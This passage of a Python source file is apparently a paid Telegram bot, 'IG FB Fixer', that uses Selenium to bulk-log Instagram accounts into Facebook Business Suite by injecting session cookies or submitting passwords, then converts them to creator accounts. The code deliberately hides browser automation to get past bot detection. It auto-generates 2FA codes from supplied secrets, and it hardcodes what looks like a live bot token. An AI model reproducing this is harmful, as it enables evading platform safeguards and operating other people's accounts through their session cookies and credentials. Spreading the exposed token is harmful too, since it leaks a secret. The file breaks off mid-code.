import os
import sys
import time
import getpass
import uuid
import base64
import hashlib
import hmac
import struct
import json
import threading
import queue
import asyncio
from datetime import datetime, timedelta
from concurrent.futures import ThreadPoolExecutor
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, CallbackQueryHandler, filters, ContextTypes

# Selenium 4+ natively manages drivers, no ChromeDriverManager needed

import builtins
_print = builtins.print
def print(*args, **kwargs):
    kwargs.setdefault('flush', True)
    _print(*args, **kwargs)
builtins.print = print

# Disable all screenshots globally by overriding the save_screenshot method
from selenium.webdriver.remote.webdriver import WebDriver
original_save_screenshot = WebDriver.save_screenshot
def fake_save_screenshot(self, filename):
    # Simply bypass screenshot file writes
    return True
WebDriver.save_screenshot = fake_save_screenshot

_input = builtins.input
def input(prompt=""):
    sys.stdout.flush()
    sys.stderr.flush()
    return _input(prompt)
builtins.input = input

# ====================== BOLD SANS CONVERTER ======================
_BOLD_SANS_MAP = {}
_normal_upper = "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
_normal_lower = "abcdefghijklmnopqrstuvwxyz"
_normal_digits = "0123456789"
_bold_upper = "𝗔𝗕𝗖𝗗𝗘𝗙𝗚𝗛𝗜𝗝𝗞🇱𝗠𝗡𝗢𝗣𝗤𝗥𝗦𝗧𝗨𝗩𝗪𝗫𝗬𝗭"
_bold_lower = "𝗮𝗯𝗰𝗱𝗲𝗳𝗴𝗵𝗶𝗷𝗸𝗹𝗺𝗻𝗼𝗽𝗾𝗿𝘀𝘁𝘂𝘃𝘄𝘅𝘆𝘇"
_bold_digits = "𝟬𝟭𝟮𝟯𝟰𝟱𝟲𝟳𝟴𝟵"

for _i, _c in enumerate(_normal_upper):
    _BOLD_SANS_MAP[_c] = _bold_upper[_i]
for _i, _c in enumerate(_normal_lower):
    _BOLD_SANS_MAP[_c] = _bold_lower[_i]
for _i, _c in enumerate(_normal_digits):
    _BOLD_SANS_MAP[_c] = _bold_digits[_i]


def bs(text):
    if not text:
        return text
    return "".join(_BOLD_SANS_MAP.get(c, c) for c in str(text))


# ====================== PREMIUM CUSTOM EMOJIS ======================
CE = {
    "crown": 5039727497143387500, "bolt": 5042334757040423886,
    "brain": 5040030395416969985, "shield": 5042328396193864923,
    "star": 5042176294222037888, "gem": 5042050649248760772,
    "check": 5039793437776282663, "fire": 5039644681583985437,
    "party": 5039778134807806727, "search": 5039649904264217620,
    "chart": 5042290883949495533, "pin": 5039600026809009149,
    "joker": 5039998939076494446, "plus": 5039891861246838069,
    "cross": 5040042498634810056, "info": 5042306247047513767,
    "gift": 5041975203853239332, "eyes": 5039623284056917259,
    "trash": 5039614900280754969, "tick": 5039844895779455925,
    "stop": 5039671744172917707, "warn": 5039665997506675838,
    "link": 5042101437237036298, "globe": 5042186567783809934,
    "restart": 5413554170668032766, "online": 5413813953685923984,
    "declined": 4956612582816351459,
}
PE = "⭐"


def pe(name, default="⭐"):
    """Helper to generate TG Premium custom emoji HTML tags"""
    emoji_id = CE.get(name, 5042176294222037888)
    return f'<tg-emoji emoji-id="{emoji_id}">{default}</tg-emoji>'


# ==================== TELEGRAM BOT CONFIGURATION ====================
BOT_TOKEN = "8740101044:AAHaS_6xu6oeOzmwvngmgwXA2UPc_v9pP20"  # Replace with your bot token
BOT_OWNER_USERNAME = "@PrimeTheOfficialNew"
BOT_NAME = "IG FB Fixer"

# Admin user IDs (store the first user as admin)
ADMIN_USER_IDS = []  # Will be populated when first user starts the bot

# Subscription data storage
SUBSCRIPTIONS = {}  # user_id: {"expires": datetime, "allowed_accounts": int, "total_processed": int}
PENDING_APPROVALS = {}  # user_id: {"data": {}, "timestamp": datetime, "username": str, "type": str}
PROCESS_QUEUE = queue.Queue()
ACTIVE_PROCESSES = {}
PROCESS_HISTORY = {}
TOTAL_PROCESSED = 0
BOT_START_TIME = datetime.now()

# High-Concurrency Queue Manager (Handles 100+ requests without crashing)
MAX_CONCURRENT_WORKERS = 5
EXECUTOR = ThreadPoolExecutor(max_workers=MAX_CONCURRENT_WORKERS, thread_name_prefix="FB_Fixer")
DATA_LOCK = threading.Lock()
MAIN_LOOP = None

def ensure_main_loop():
    """Store the active asyncio loop so worker threads can publish live updates."""
    global MAIN_LOOP
    try:
        running_loop = asyncio.get_running_loop()
    except RuntimeError:
        return
    if MAIN_LOOP is None or MAIN_LOOP.is_closed() or MAIN_LOOP != running_loop:
        MAIN_LOOP = running_loop

# File for persistent storage
DATA_FILE = "bot_data.json"

# The target Facebook Business Suite login page url
FB_LOGIN_URL = (
    "https://business.facebook.com/business/loginpage/"
    "?next=https%3A%2F%2Fbusiness.facebook.com%2F%3Fnav_ref%3Dbiz_unified_f3_login_page_to_mbs"
    "&login_options%5B0%5D=FB&login_options%5B1%5D=IG&login_options%5B2%5D=SSO"
    "&config_ref=biz_login_tool_flavor_mbs"
)

# ==================== DATA PERSISTENCE ====================
def load_data():
    global ADMIN_USER_IDS, SUBSCRIPTIONS, PENDING_APPROVALS, TOTAL_PROCESSED, BOT_START_TIME
    with DATA_LOCK:
        try:
            if os.path.exists(DATA_FILE):
                with open(DATA_FILE, 'r') as f:
                    data = json.load(f)
                    ADMIN_USER_IDS = data.get("admin_ids", [])
                    SUBSCRIPTIONS = data.get("subscriptions", {})
                    TOTAL_PROCESSED = data.get("total_processed", 0)
                    # Convert string dates back to datetime
                    for uid in SUBSCRIPTIONS:
                        if "expires" in SUBSCRIPTIONS[uid]:
                            SUBSCRIPTIONS[uid]["expires"] = datetime.fromisoformat(SUBSCRIPTIONS[uid]["expires"])
                    print(f"✅ Loaded data: {len(ADMIN_USER_IDS)} admins, {len(SUBSCRIPTIONS)} subscriptions")
        except Exception as e:
            print(f"⚠️ Error loading data: {e}")

def save_data():
    with DATA_LOCK:
        try:
            data = {
                "admin_ids": ADMIN_USER_IDS,
                "subscriptions": {},
                "total_processed": TOTAL_PROCESSED
            }
            # Convert datetime to string for JSON
            for uid in SUBSCRIPTIONS:
                data["subscriptions"][uid] = {
                    "expires": SUBSCRIPTIONS[uid]["expires"].isoformat() if SUBSCRIPTIONS[uid]["expires"] else None,
                    "allowed_accounts": SUBSCRIPTIONS[uid]["allowed_accounts"],
                    "total_processed": SUBSCRIPTIONS[uid].get("total_processed", 0)
                }
            with open(DATA_FILE, 'w') as f:
                json.dump(data, f, indent=2)
            print(f"💾 Data saved successfully")
        except Exception as e:
            print(f"⚠️ Error saving data: {e}")

# ==================== COOKIE HANDLING FUNCTIONS ====================

def parse_cookie_header_string(cookie_str):
    """Parses standard cookie header string format: key1=val1; key2=val2"""
    cookies = []
    pairs = cookie_str.strip().split(';')
    for pair in pairs:
        pair = pair.strip()
        if not pair or '=' not in pair:
            continue
        key, value = pair.split('=', 1)
        cookies.append({
            "name": key.strip(),
            "value": value.strip(),
            "domain": ".instagram.com",
            "path": "/"
        })
    return cookies

def sanitize_cookie(cookie):
    """Sanitize cookie dictionaries so Selenium accepts them."""
    valid_cookie = {}
    if "name" in cookie:
        valid_cookie["name"] = str(cookie["name"])
    if "value" in cookie:
        valid_cookie["value"] = str(cookie["value"])
    
    domain = str(cookie.get("domain", ".instagram.com"))
    valid_cookie["domain"] = domain if domain.startswith(".") else f".{domain}"
    valid_cookie["path"] = str(cookie.get("path", "/"))
        
    if "secure" in cookie and isinstance(cookie["secure"], bool):
        valid_cookie["secure"] = cookie["secure"]
    if "httpOnly" in cookie and isinstance(cookie["httpOnly"], bool):
        valid_cookie["httpOnly"] = cookie["httpOnly"]
        
    return valid_cookie

def handle_continue_screen(driver):
    """Detects and clicks the blue 'Continue' / 'Continue as...' button on the One Tap screen."""
    print("Checking for 'Continue' button on One Tap screen...")
    
    continue_selectors = [
        "//button[contains(text(), 'Continue')]",
        "//button[contains(., 'Continue')]",
        "//a[contains(text(), 'Continue')]",
        "//div[@role='button' and contains(., 'Continue')]",
        "//button[type='button' and contains(., 'Continue')]"
    ]
    
    for selector in continue_selectors:
        try:
            elements = driver.find_elements(By.XPATH, selector)
            for el in elements:
                if el.is_displayed():
                    print(f"✅ Found 'Continue' button with text: '{el.text.strip()}'. Clicking...")
                    try:
                        el.click()
                    except Exception as click_err:
                        print(f"Standard click failed ({click_err}), using JS click...")
                        driver.execute_script("arguments[0].click();", el)
                    time.sleep(5)
                    return True
        except Exception as e:
            continue
            
    print("ℹ️ No active 'Continue' button detected.")
    return False

def perform_cookie_login(driver, cookies):
    """Performs login using cookies instead of credentials."""
    print("\n🍪 Attempting cookie-based login...")
    
    try:
        # Step 1: Establish domain context
        print("📍 Navigating to Instagram to establish domain context...")
        driver.get("https://www.instagram.com")
        time.sleep(3)
        
        # Step 2: Inject cookies
        print(f"📥 Injecting {len(cookies)} cookies...")
        injected_count = 0
        for cookie in cookies:
            try:
                clean_cookie = sanitize_cookie(cookie)
                driver.add_cookie(clean_cookie)
                injected_count += 1
            except Exception as e:
                print(f"⚠️ Skipped cookie ({cookie.get('name')}): {e}")
                
        print(f"✅ Successfully injected {injected_count} cookies.")
        
        # Step 3: Reload page
        print("🔄 Reloading page with injected session...")
        driver.refresh()
        time.sleep(5)
        
        # Step 4: Handle One-Tap 'Continue' screen if present
        handle_continue_screen(driver)
        
        # Step 5: Verify final login status
        current_url = driver.current_url.lower()
        body_text = driver.find_element(By.TAG_NAME, "body").text.lower()
        
        nav_elements = driver.find_elements(By.XPATH, "//a[contains(@href, 'direct/inbox') or contains(@href, 'explore') or @aria-label='Home']")
        
        is_logged_in = False
        if any(kw in current_url for kw in ["accounts/onetap", "instagram.com/direct", "instagram.com/explore"]) or len(nav_elements) > 0:
            is_logged_in = True
        elif "login" not in current_url and "phone number, username, or email" not in body_text:
            is_logged_in = True

        print("\n================ LOGIN RESULT ================")
        if is_logged_in:
            print("✅ STATUS: SUCCESS - Authenticated via cookies!")
            print(f"📍 Current URL: {driver.current_url}")
            return True
        else:
            print("❌ STATUS: FAILED - Cookie expired or invalid.")
            print(f"📍 Current URL: {driver.current_url}")
            return False
        print("===============================================")
        
    except Exception as e:
        print(f"❌ Error during cookie login: {e}")
        return False

def get_totp_code(secret):
    if not secret:
        return None
    try:
        # Standard TOTP algorithm
        secret = secret.replace(" ", "").upper()
        # Add padding if necessary
        padding = len(secret) % 8
        if padding != 0:
            secret += "=" * (8 - padding)
        key = base64.b32decode(secret)
        counter = struct.pack(">Q", int(time.time() / 30))
        mac = hmac.new(key, counter, hashlib.sha1).digest()
        offset = mac[-1] & 0x0F
        binary = struct.unpack(">I", mac[offset:offset+4])[0] & 0x7FFFFFFF
        code = binary % 1000000
        return f"{code:06d}"
    except Exception as e:
        print(f"Error generating TOTP code: {e}")
        return None

def handle_cookies(driver):
    try:
        # Search for common cookie/consent button texts
        cookie_texts = [
            "Allow all cookies", "Allow essential and optional cookies", 
            "Decline optional cookies", "Accept All", "Accept", "Allow", "Agree",
            "Allow essential", "Accept cookies"
        ]
        for text in cookie_texts:
            # Check for matches case-insensitively
            btns = driver.find_elements(By.XPATH, f"//button[contains(translate(text(), 'ABCDEFGHIJKLMNOPQRSTUVWXYZ', 'abcdefghijklmnopqrstuvwxyz'), '{text.lower()}')]")
            for btn in btns:
                if btn.is_displayed():
                    btn.click()
                    print(f"Clicked cookie/consent dialog button: '{text}'")
                    time.sleep(2)
                    return
    except Exception:
        pass

def perform_login_inputs(driver, username, password):
    # Wait for username input field to load
    print("Locating username and password fields...")
    username_field = None
    password_field = None
    
    # Try to locate the elements for up to 30 seconds
    start_wait = time.time()
    while time.time() - start_wait < 30:
        # 1. Search for username field
        selectors_user = [
            (By.NAME, "username"),
            (By.NAME, "email"),
            (By.XPATH, "//input[@name='username' or @name='email']"),
            (By.XPATH, "//input[contains(@placeholder, 'username') or contains(@placeholder, 'Phone number') or contains(@placeholder, 'Email') or contains(@placeholder, 'Mobile number')]")
        ]
        for by_type, selector in selectors_user:
            try:
                elems = driver.find_elements(by_type, selector)
                if elems:
                    displayed_elems = [el for el in elems if el.is_displayed()]
                    username_field = displayed_elems[0] if displayed_elems else elems[0]
                    break
            except Exception:
                continue
        
        # 2. Search for password field
        selectors_pass = [
            (By.NAME, "password"),
            (By.NAME, "pass"),
            (By.XPATH, "//input[@name='password' or @name='pass']"),
            (By.XPATH, "//input[contains(@placeholder, 'Password') or contains(@placeholder, 'password')]")
        ]
        for by_type, selector in selectors_pass:
            try:
                elems = driver.find_elements(by_type, selector)
                if elems:
                    displayed_elems = [el for el in elems if el.is_displayed()]
                    password_field = displayed_elems[0] if displayed_elems else elems[0]
                    break
            except Exception:
                continue
        
        if username_field and password_field:
            break
        time.sleep(1)
        
    if not username_field or not password_field:
        print("\n[ERROR] Failed to locate login input fields. Page layout may have changed, or you might be blocked by bot-detection.")
        print(f"Current URL: {driver.current_url}")
        print(f"Page Title: {driver.title}")
        pass
        return False
        
    print("Submitting login credentials...")
    username_field.clear()
    username_field.send_keys(username)
    password_field.clear()
    password_field.send_keys(password)
    
    # Locate and click submit button
    login_btn = None
    btn_selectors = [
        "button[type='submit']",
        "input[type='submit']",
        "//button[contains(text(), 'Log in') or contains(text(), 'Log In')]",
        "//input[@type='submit']",
        "button"
    ]
    for sel in btn_selectors:
        try:
            if sel.startswith("//"):
                elems = driver.find_elements(By.XPATH, sel)
            else:
                elems = driver.find_elements(By.CSS_SELECTOR, sel)
            if elems:
                displayed_elems = [el for el in elems if el.is_displayed()]
                login_btn = displayed_elems[0] if displayed_elems else elems[0]
                break
        except:
            continue
            
    if login_btn:
        try:
            login_btn.click()
        except Exception as click_err:
            print(f"Standard click failed: {click_err}. Attempting click via JavaScript...")
            try:
                driver.execute_script("arguments[0].click();", login_btn)
            except Exception as js_err:
                print(f"JavaScript click failed: {js_err}. Attempting standard form submission...")
                username_field.submit()
    else:
        print("Warning: Could not find login button. Attempting standard form submission...")
        username_field.submit()
    return True

def save_timeout_screenshot(driver, label):
    # Disabled by user request
    pass

def handle_interactive_verification(driver, two_factor_key=None):
    # Loop to continuously monitor and prompt for inputs if page requires verification
    last_url = ""
    print("\nEntering interactive verification check...")
    while True:
        try:
            current_url = driver.current_url.lower()
            print(f"[STATUS] Verification Check... (URL: {driver.current_url})")
        except:
            break
            
        if len(driver.window_handles) == 1 and "business.facebook.com" in current_url:
            # Successfully reached the dashboard / main page
            break
            
        # Check if we are on a known login success landing page
        if "accounts/onetap" in current_url or "accounts/onetap/" in current_url:
            print("Successfully reached Instagram onetap/login page.")
            break
            
        # If we got redirected back to home page or dashboard, break
        if "instagram.com" in current_url and current_url.rstrip("/") == "https://www.instagram.com":
            print("Successfully reached Instagram Home page.")
            break
            
        # Check for visible inputs on the current page
        try:
            text_inputs = driver.find_elements(By.XPATH, "//input[@type='text' or @type='number' or not(@type)]")
            visible_inputs = [inp for inp in text_inputs if inp.is_displayed()]
        except:
            visible_inputs = []
            
        if not visible_inputs:
            # Check if there's a button we need to click (like "Send Code" or "Confirm" or "This was me")
            try:
                action_buttons = driver.find_elements(By.XPATH, "//button | //a[@role='button'] | //div[@role='button']")
                visible_buttons = [btn for btn in action_buttons if btn.is_displayed() and btn.text.strip()]
            except:
                visible_buttons = []
                
            if visible_buttons:
                # Print page info and buttons
                body_text = ""
                try:
                    body_text = driver.find_element(By.TAG_NAME, "body").text
                except:
                    pass
                print(f"\n--- Verification Action Required ---")
                print(f"Current URL: {driver.current_url}")
                print(f"Page Message: {body_text[:500]}...")
                print("Available Action Buttons:")
                for idx, btn in enumerate(visible_buttons):
                    print(f"  {idx + 1}: '{btn.text}'")
                    
                choice = input("Select a button number to click (or press Enter to wait/do manually): ").strip()
                if choice.isdigit():
                    btn_idx = int(choice) - 1
                    if 0 <= btn_idx < len(visible_buttons):
                        try:
                            visible_buttons[btn_idx].click()
                        except:
                            driver.execute_script("arguments[0].click();", visible_buttons[btn_idx])
                        print(f"Clicked button: '{visible_buttons[btn_idx].text}'")
                        time.sleep(3)
                        continue
            
            # If no inputs and no buttons, just wait or check if user did it manually
            time.sleep(2)
            if driver.current_url.lower() == last_url:
                continue
            last_url = driver.current_url.lower()
            continue
            
        # We have visible inputs! Let's print the page text and ask the user
        body_text = ""
        try:
            body_text = driver.find_element(By.TAG_NAME, "body").text
        except:
            pass
            
        print(f"\n--- Verification Input Required ---")
        print(f"Current URL: {driver.current_url}")
        print(f"Page Text:\n{body_text[:1000]}\n")
        print("Inputs found on page:")
        for idx, inp in enumerate(visible_inputs):
            name = inp.get_attribute("name") or ""
            placeholder = inp.get_attribute("placeholder") or ""
            aria_label = inp.get_attribute("aria-label") or ""
            inp_id = inp.get_attribute("id") or ""
            print(f"  Input {idx + 1}: id='{inp_id}', name='{name}', placeholder='{placeholder}', aria-label='{aria_label}'")
            
        print("\nOptions: ")
        print("  - Type the value to fill in (e.g. 123456)")
        print("  - Press Enter to skip / handle manually")
        
        user_val = ""
        if two_factor_key:
            body_text_lower = body_text.lower()
            if any(word in body_text_lower for word in ["code", "verification", "two-factor", "authenticator"]):
                user_val = get_totp_code(two_factor_key)
                if user_val:
                    print(f"Automatically generated 2FA code for verification: {user_val}")
        if not user_val:
            user_val = input("Enter value for input field (or press Enter to skip): ").strip()
        if user_val:
            try:
                visible_inputs[0].clear()
                visible_inputs[0].send_keys(user_val)
                print(f"Entered value into field 1.")
            except Exception as e:
                print(f"Could not type via Selenium: {e}. Trying JavaScript...")
                try:
                    driver.execute_script("arguments[0].value = arguments[1];", visible_inputs[0], user_val)
                except Exception as js_err:
                    print(f"JS entry failed: {js_err}")
            
            # Attempt to click the submit/confirm button automatically
            try:
                submit_selectors = [
                    "//button[contains(text(), 'Confirm') or contains(text(), 'Submit') or contains(text(), 'Continue') or contains(text(), 'Next') or contains(text(), 'Done')]",
                    "button[type='submit']",
                    "input[type='submit']"
                ]
                clicked = False
                for sel in submit_selectors:
                    if sel.startswith("//"):
                        btns = driver.find_elements(By.XPATH, sel)
                    else:
                        btns = driver.find_elements(By.CSS_SELECTOR, sel)
                    if btns:
                        disp_btns = [b for b in btns if b.is_displayed()]
                        btn_to_click = disp_btns[0] if disp_btns else btns[0]
                        try:
                            btn_to_click.click()
                        except:
                            driver.execute_script("arguments[0].click();", btn_to_click)
                        clicked = True
                        print("Clicked submit button.")
                        break
                if not clicked:
                    # Try to submit the form directly
                    visible_inputs[0].submit()
                    print("Submitted form via input field.")
            except Exception as sub_err:
                print(f"Could not auto-submit form: {sub_err}")
                
def handle_professional_conversion_step(driver):
    # State 5: "Your creator account is ready" Ready screen
    try:
        ready_elems = driver.find_elements(By.XPATH, "//*[contains(translate(., 'READY', 'ready'), 'is ready') or contains(translate(., 'READY', 'ready'), 'account is ready')]")
        if ready_elems:
            done_btns = driver.find_elements(By.XPATH, "//button[text()='Done' or contains(text(), 'Done')] | //*[text()='Done']")
            for btn in done_btns:
                if btn.is_displayed():
                    print("[STATE RECOGNIZED] On Ready Screen. Clicking final 'Done'...")
                    try:
                        btn.click()
                    except:
                        driver.execute_script("arguments[0].click();", btn)
                    
                    # Wait 5 seconds to let Instagram server process the conversion changes
                    time.sleep(5)
                    
                    # Close the popup tab immediately after clicking final 'Done'
                    print("Closing professional conversion popup tab...")
                    try:
                        driver.close()
                    except Exception as close_err:
                        print(f"Could not close popup tab: {close_err}")
                    return True
    except Exception as e:
        print(f"Error in State 5: {e}")

    # State 4: "Switch to a professional account?" Confirmation Modal
    try:
        switch_elems = driver.find_elements(By.XPATH, "//*[contains(text(), 'Switch to a professional account') or contains(text(), 'Switch to a professional')]")
        if switch_elems:
            continue_btns = driver.find_elements(By.XPATH, "//button[contains(text(), 'Continue')] | //*[text()='Continue'] | //div[contains(text(), 'Continue')]")
            for btn in continue_btns:
                if btn.is_displayed() and not any(word in btn.text.lower() for word in ["cancel", "decline", "back"]):
                    print("[STATE RECOGNIZED] On Switch Confirmation Modal. Clicking 'Continue'...")
                    try:
                        btn.click()
                    except:
                        driver.execute_script("arguments[0].click();", btn)
                    time.sleep(4)
                    return True
    except Exception as e:
        print(f"Error in State 4: {e}")

    # State 3: Category Selection Screen
    try:
        cat_elems = driver.find_elements(By.XPATH, "//*[contains(text(), 'Select a category') or contains(text(), 'What category best describes you') or .//input[contains(@placeholder, 'Search')]]")
        if cat_elems:
            print("[STATE RECOGNIZED] On Category Selection Screen. Selecting 'Art'...")
            # Target the text label, its parent div container, and its checkbox toggle wrapper
            art_opt = driver.find_elements(By.XPATH, "//*[text()='Art'] | //*[contains(text(), 'Art')]/ancestor::div[1] | //div[contains(., 'Art')]")
            category_selected = False
            if art_opt:
                for el in art_opt:
                    if el.is_displayed():
                        try:
                            el.click()
                        except:
                            pass
                        try:
                            driver.execute_script("arguments[0].click();", el)
                        except:
                            pass
                        print("Selected category: Art")
                        category_selected = True
                        break
            
            # Click Done button
            done_btns = driver.find_elements(By.XPATH, "//button[contains(text(), 'Done')] | //div[contains(text(), 'Done')] | //*[text()='Done']")
            for btn in done_btns:
                if btn.is_displayed() and "done" in btn.text.lower():
                    print("Clicking 'Done' button...")
                    try:
                        btn.click()
                    except:
                        driver.execute_script("arguments[0].click();", btn)
                    time.sleep(4)
                    return True
    except Exception as e:
        print(f"Error in State 3: {e}")

    # State 2: Creator Benefits/Info Screen (contains next but no Creator selection options)
    try:
        desc_elems = driver.find_elements(By.XPATH, "//*[contains(text(), 'Which best describes you') or contains(text(), 'Which best describes')]")
        # Ensure we are not on the State 1 Creator selection screen where desc_elems is present
        if not desc_elems:
            info_elems = driver.find_elements(By.XPATH, "//*[contains(text(), 'Best for public figures') or contains(text(), 'Flexible profile controls') or contains(text(), 'More growth tools')]")
            if info_elems:
                next_btns = driver.find_elements(By.XPATH, "//button[contains(text(), 'Next')] | //div[contains(text(), 'Next')] | //*[text()='Next']")
                for btn in next_btns:
                    if btn.is_displayed() and "next" in btn.text.lower():
                        print("[STATE RECOGNIZED] On Creator Info Screen. Clicking 'Next'...")
                        try:
                            btn.click()
                        except:
                            driver.execute_script("arguments[0].click();", btn)
                        time.sleep(4)
                        return True
    except Exception as e:
        print(f"Error in State 2: {e}")

    # State 1: "Which best describes you?" Selection Screen
    try:
        desc_elems = driver.find_elements(By.XPATH, "//*[contains(text(), 'Which best describes you') or contains(text(), 'Which best describes')]")
        creator_opt = None
        if desc_elems:
            # We are on the Creator/Business step
            selectors = ["//*[text()='Creator']", "//div[contains(text(), 'Creator')]", "//span[contains(text(), 'Creator')]"]
            for sel in selectors:
                elems = driver.find_elements(By.XPATH, sel)
                for el in elems:
                    if el.is_displayed():
                        creator_opt = el
                        break
                if creator_opt:
                    break
            
            if creator_opt:
                print("[STATE RECOGNIZED] On Creator Selection Screen. Selecting 'Creator'...")
                try:
                    creator_opt.click()
                except:
                    driver.execute_script("arguments[0].click();", creator_opt)
                time.sleep(1.5)
                
            next_btns = driver.find_elements(By.XPATH, "//button[contains(text(), 'Next')] | //div[contains(text(), 'Next')] | //*[text()='Next']")
            for btn in next_btns:
                if btn.is_displayed() and "next" in btn.text.lower():
                    print("Clicking 'Next' button...")
                    try:
                        btn.click()
                    except:
                        driver.execute_script("arguments[0].click();", btn)
                    time.sleep(4)
                    return True
    except Exception as e:
        print(f"Error in State 1: {e}")
        
    return False

# ==================== MAIN AUTOMATION FUNCTION ====================

def run_automation(username=None, password=None, two_factor_key=None, cookies=None, use_cookies=False, is_last=True, status_callback=None):
    """Main automation function that handles both cookie and credential login"""
    def report_step(step_number, title, detail=""):
        msg = f"Step {step_number}/6: {title}"
        if detail:
            msg += f" ({detail})"
        print(f"\n[STATUS] {msg}")
        if status_callback:
            try:
                status_callback(step_number, title, detail)
            except Exception as cb_err:
                print(f"Status callback error: {cb_err}")

    report_step(1, "🌐 Initializing Chrome Session", "Launching Chrome browser engine")

    # If using cookies, we don't need username/password
    if use_cookies and cookies:
        print(f"\n🍪 Attempting cookie-based login for account with {len(cookies)} cookies...")
    elif not username or not password:
        print("Error: Username and password are required for credential-based login.")
        return False

    print("\nSetting up Chrome Driver...")
    options = webdriver.ChromeOptions()
    options.add_argument("--disable-blink-features=AutomationControlled")
    options.add_experimental_option("excludeSwitches", ["enable-automation"])
    options.add_experimental_option('useAutomationExtension', False)
    # Auto-disable notification prompts
    prefs = {"profile.default_content_setting_values.notifications": 2}
    options.add_experimental_option("prefs", prefs)
    
    # Auto-detect headless Linux environments (like remote SSH sessions)
    is_linux = sys.platform.startswith('linux')
    is_headless = is_linux and not os.environ.get("DISPLAY")
    
    if is_headless:
        print("Remote/Headless Linux environment detected. Enabling Headless Chrome options...")
        options.add_argument("--headless=new")
        options.add_argument("--no-sandbox")
        options.add_argument("--disable-dev-shm-usage")
        options.add_argument("--disable-gpu")
        options.add_argument("--lang=en-US")
        # Standard desktop window size
        options.add_argument("--window-size=1920,1080")
    else:
        print("Desktop GUI environment detected. Running headfully...")
        options.add_argument("--start-maximized")
    
    try:
        print("Initializing ChromeDriver (using Selenium's native manager)...")
        print("[INFO] (If this step hangs, run 'pkill -f chrome' and 'pkill -f chromedriver' in another terminal to clear zombie browser processes.)")
        driver = webdriver.Chrome(options=options)
        print("ChromeDriver initialized successfully!")
    except Exception as e:
        print(f"\n[ERROR] Failed to initialize Chrome Driver: {e}")
        if is_linux:
            print("\nTo fix this on Ubuntu/Linux, please verify that Google Chrome is installed:")
            print("  wget https://dl.google.com/linux/direct/google-chrome-stable_current_amd64.deb")
            print("  sudo apt install ./google-chrome-stable_current_amd64.deb")
            print("Alternatively, install Chromium:")
            print("  sudo apt update && sudo apt install -y chromium-browser chromium-chromedriver")
        return False
    
    # Set webdriver property to undefined to make bot-detection harder
    try:
        driver.execute_cdp_cmd("Page.addScriptToEvaluateOnNewDocument", {
            "source": "Object.defineProperty(navigator, 'webdriver', {get: () => undefined})"
        })
    except Exception as e:
        print(f"Warning: Could not set navigator.webdriver override: {e}")

    try:
        # Step 1: Login to Instagram (either via cookies or credentials)
        report_step(2, "🔑 Instagram Session Authentication", "Injecting cookies or authenticating credentials")
        logged_in = False
        
        if use_cookies and cookies:
            # Use cookie-based login
            logged_in = perform_cookie_login(driver, cookies)
            if not logged_in:
                print("Cookie login failed. Falling back to credential login...")
                use_cookies = False
                # Reset cookies flag and try credential login
                if username and password:
                    pass  # Will fall through to credential login
                else:
                    raise Exception("Cookie login failed and no credentials provided for fallback.")
        
        # If cookies weren't used or failed, try credential login
        if not logged_in and not use_cookies:
            # Original credential login flow
            for login_attempt in range(1, 3):
                print(f"\nNavigating to Instagram Login Page (Attempt {login_attempt}/2)...")
                driver.get("https://www.instagram.com/accounts/login/")
                
                time.sleep(3)
                handle_cookies(driver)
                
                # Locate username and password fields and submit
                if not perform_login_inputs(driver, username, password):
                    if login_attempt == 2:
                        raise Exception("Failed to locate username or password fields.")
                    continue
                
                # Detect if we need 2FA/Security Code or if login succeeded
                print("Waiting to see if 2FA/Security Code is requested...")
                
                choice_submitted = False
                choice_submitted_time = None
                html_printed = False
                # Poll for 50 seconds to check if logged in, if 2FA choice page appears, or if 2FA code is requested
                start_time = time.time()
                last_screenshot_time = time.time()
                for i in range(100):
                    time.sleep(0.5)
                    
                    # Timeout monitor check (>10 seconds)
                    if time.time() - start_time > 10 and time.time() - last_screenshot_time >= 10:
                        save_timeout_screenshot(driver, "step1_login_wait")
                        last_screenshot_time = time.time()
                    
                    # Save screenshot periodically to monitor page load/state (every 6 seconds)
                    if i % 12 == 0:
                        try:
                            print(f"[STATUS] Waiting... (URL: {driver.current_url})")
                        except:
                            pass
                    
                    # Check for bad credentials/login error alerts
                    error_alerts = driver.find_elements(By.XPATH, "//p[@role='alert'] | //div[contains(text(), 'incorrect') or contains(text(), 'belong')]")
                    credentials_error = False
                    for err in error_alerts:
                        if err.is_displayed():
                            print(f"\n[LOGIN ERROR DETECTED] Instagram says: {err.text}")
                            credentials_error = True
                            break
                    if credentials_error:
                        # Break out of polling so we can refresh/retry
                        break
                    
                    # Check for human verification / CAPTCHA / checkpoint error pages
                    try:
                        body_text = driver.find_element(By.TAG_NAME, "body").text
                        body_text_lower = body_text.lower()
                        human_verification_keywords = [
                            "confirm you're human",
                            "confirm your identity",
                            "help us confirm you own this account",
                            "suspicious activity",
                            "we detected unusual activity",
                            "checkpoint",
                            "robot",
                            "captcha"
                        ]
                        if any(kw in body_text_lower for kw in human_verification_keywords):
                            print(f"\n[HUMAN VERIFICATION DETECTED] Instagram is asking for CAPTCHA/Identity confirmation.")
                            print(f"Body snippet: {body_text[:300]}")
                            raise Exception("Account requires human confirmation (CAPTCHA / identity verification). Skipping.")
                    except Exception as body_err:
                        if "identity verification" in str(body_err):
                            raise body_err
                    
                    # Self-healing: if still on the login page after 12 seconds, try to re-submit
                    current_url = driver.current_url.lower()
                    if "accounts/login" in current_url and time.time() - start_time > 12:
                        try:
                            login_btn = driver.find_element(By.CSS_SELECTOR, "button[type='submit']")
                            if login_btn.is_displayed():
                                print("[SELF-HEALING] Still on login page. Retrying click on Login button...")
                                try:
                                    login_btn.click()
                                except:
                                    driver.execute_script("arguments[0].click();", login_btn)
                        except:
                            pass
                    
                    # 1. Check if 2FA choice/selection screen is present
                    choices = [
                        ("Authentication App", "//span[contains(text(), 'Authentication') or contains(text(), 'Google Authenticator') or contains(translate(text(), 'DUO', 'duo'), 'duo')]"),
                        ("Text message / SMS", "//span[contains(text(), 'Text message') or contains(text(), 'SMS') or contains(text(), 'text message')]"),
                        ("WhatsApp", "//span[contains(text(), 'WhatsApp')]"),
                        ("Backup code", "//span[contains(text(), 'Backup code')]")
                    ]
                    visible_choices = []
                    for name, xpath in choices:
                        try:
                            elems = driver.find_elements(By.XPATH, xpath)
                            for el in elems:
                                if el.is_displayed():
                                    visible_choices.append((name, el))
